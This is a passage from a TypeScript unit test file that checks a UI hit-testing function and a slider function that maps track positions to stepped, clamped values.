    expect(cut).toBeDefined();
    const x = cut!.rect.x + cut!.rect.w / 2;
    expect(hitTest(l, x, l.content.y + l.content.h - 1)).toBe(l.hits.indexOf(cut!));
    expect(hitTest(l, x, l.content.y + l.content.h + 1)).toBe(-1);
    // And the header wins over anything.
    expect(l.hits[at(l, 'host:stop')].key).toBe('host:stop');
  });
});

describe('sliderValue', () => {
  const t = { min: 0, max: 1, step: 0.05, trackX: 100, trackW: 200 };
  it('maps the track to the range, on a step, clamped', () => {
    expect(sliderValue(t, 100)).toBe(0);
    expect(sliderValue(t, 300)).toBe(1);
    expect(sliderValue(t, 0)).toBe(0);
    expect(sliderValue(t, 9999)).toBe(1);
    expect(sliderValue(t, 161)).toBe(0.3);
    expect(sliderValue({ ...t, min: -12, max: 12, step: 1 }, 205)).toBe(1);
    // A step that does not divide the range never goes past the end.
    expect(sliderValue({ ...t, min: 0, max: 10, step: 4 }, 300)).toBe(10);
    expect(sliderValue({ ...t, trackW: 0 }, 150)).toBe(0);
  });
});
